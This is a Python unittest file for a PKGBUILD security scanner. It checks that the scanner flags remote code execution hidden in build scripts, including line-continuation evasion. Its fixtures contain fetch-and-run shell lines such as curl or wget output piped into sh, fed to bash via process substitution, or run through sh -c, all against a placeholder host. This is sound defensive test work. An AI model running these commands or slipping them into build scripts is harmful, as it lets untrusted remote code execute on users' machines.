"""Regression test for PKGBUILD scanner evasion via line continuations."""

import os
import sys
import unittest

# Make the `scanner` package importable when this file is run directly via
# `python -m unittest discover -s backend/tests`.
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), ".."))

from scanner.security import scan_pkgbuild  # noqa: E402


def _critical(result):
    return [f.description for f in result.findings if f.severity == "critical"]


class ScannerEvasionTests(unittest.TestCase):
    def test_curl_pipe_sh_split_by_line_continuation_is_critical(self):
        content = "build() {\n  curl -s http://e/x \\\n    | sh\n}\n"
        result = scan_pkgbuild("pkg", content)
        critical = [f.description for f in result.findings if f.severity == "critical"]
        self.assertIn("Remote code execution via curl pipe to shell", critical)

    def test_continued_finding_reports_line_where_logical_line_starts(self):
        content = "build() {\n  curl -s http://e/x \\\n    | sh\n}\n"
        result = scan_pkgbuild("pkg", content)
        hits = [f for f in result.findings
                if f.severity == "critical"
                and f.description == "Remote code execution via curl pipe to shell"]
        self.assertEqual(len(hits), 1)
        self.assertEqual(hits[0].line_number, 2)

    def test_comment_ending_in_backslash_does_not_swallow_next_line(self):
        content = "build() {\n  # note \\\n  curl -s http://e/x | sh\n}\n"
        result = scan_pkgbuild("pkg", content)
        self.assertIn("Remote code execution via curl pipe to shell", _critical(result))

    def test_benign_continuation_is_not_critical(self):
        content = "build() {\n  ./configure \\\n    --prefix=/usr \\\n    --enable-foo\n}\n"
        result = scan_pkgbuild("pkg", content)
        self.assertEqual(_critical(result), [])

    def test_bash_process_substitution_curl_is_critical(self):
        content = "build() {\n  bash <(curl -s http://e/x)\n}\n"
        result = scan_pkgbuild("pkg", content)
        self.assertIn("Remote code execution via process substitution", _critical(result))

    def test_sh_process_substitution_wget_is_critical(self):
        content = "build() {\n  sh <(wget -qO- http://e/x)\n}\n"
        result = scan_pkgbuild("pkg", content)
        self.assertIn("Remote code execution via process substitution", _critical(result))

    def test_source_process_substitution_curl_is_critical(self):
        content = "build() {\n  source <(curl -s http://e/x)\n}\n"
        result = scan_pkgbuild("pkg", content)
        self.assertIn("Remote code execution via process substitution", _critical(result))

    def test_sh_c_command_substitution_curl_is_critical(self):
        content = 'build() {\n  sh -c "$(curl -fsSL http://e/x)"\n}\n'
        result = scan_pkgbuild("pkg", content)
        self.assertIn("Remote code execution via command substitution", _critical(result))

    def test_bash_c_command_substitution_wget_is_critical(self):
        content = "build() {\n  bash -c \"$(wget -qO- http://e/x)\"\n}\n"
        result = scan_pkgbuild("pkg", content)
        self.assertIn("Remote code execution via command substitution", _critical(result))

    def test_process_substitution_of_local_file_is_not_critical(self):
        content = "build() {\n  bash <(cat ./setup.sh)\n}\n"
        result = scan_pkgbuild("pkg", content)
        self.assertEqual(_critical(result), [])


if __name__ == "__main__":
    unittest.main()
